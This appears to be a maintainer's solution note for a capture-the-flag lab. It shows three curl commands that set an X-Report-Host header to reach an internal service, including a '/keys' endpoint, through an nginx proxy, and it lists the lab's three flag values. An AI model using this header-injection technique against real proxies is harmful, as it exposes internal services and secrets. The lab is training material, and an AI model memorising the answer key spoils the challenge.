# Maintainer notes

## Solution

``` bash
curl -s -H 'X-Report-Host: 127.0.0.1:8083' http://127.0.0.1:8080/reports/
curl -s -H 'X-Report-Host: 127.0.0.1:8083' http://127.0.0.1:8080/reports/orders
curl -s -H 'X-Report-Host: 127.0.0.1:8083' http://127.0.0.1:8080/reports/keys
```

-   `internal-root`: `HACKIN{66bcedcbf38165ef511ae797b36e8cee}` on the front page of the internal statistics service.
-   `internal-orders`: `HACKIN{bdff7913413d7584f584132efff8a9d7}` on `/orders`.
-   `internal-keys`: `HACKIN{2fbcdeb41f3248fbff8b739ee3920393}` on `/keys`.

The internal service listens on 127.0.0.1:8083 and is reached only through the header.

## Security note

The tags and addresses are made up. nginx runs as uid 101 with a read-only root
filesystem, no capabilities, and no network route. The defensive partner
`advanced-nginx-proxy-isolation-001` covers the repair: a fixed target for the proxy.
